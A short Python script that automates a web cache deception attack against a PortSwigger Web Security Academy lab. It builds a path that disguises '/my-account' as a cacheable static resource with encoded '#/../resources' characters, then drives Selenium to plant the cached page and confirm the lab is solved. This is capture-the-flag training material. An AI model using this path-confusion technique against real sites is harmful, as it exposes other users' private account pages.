from LAB_selenium import main as start_selenium
import sys
import re
import time

def main():
    lab_id = sys.argv[1].strip()
    if not re.fullmatch(r"[a-zA-Z0-9-]+", lab_id):
        print("LAB_ID must contain only letters, numbers, and hyphens.")
        return 1

    base_url = f"https://{lab_id}.web-security-academy.net"
    # generate a new uuid for the next request to avoid hitting the cache again
    uuid = str(int(time.time() * 1000))
    caching_path = "/my-account" + f"%23%2f%2e%2e%2fresources" + "?carlito" + uuid
    page_to_be_cached = base_url + caching_path
    if start_selenium(4, lab_id=lab_id, uuid=uuid, page_to_be_cached=page_to_be_cached, exploit=True)==1:
        time.sleep(2)
        if start_selenium(4, lab_id=lab_id, page_to_be_cached=page_to_be_cached, exploit=False)==1:
            print("Risolto!")

if __name__ == "__main__":
    sys.exit(main())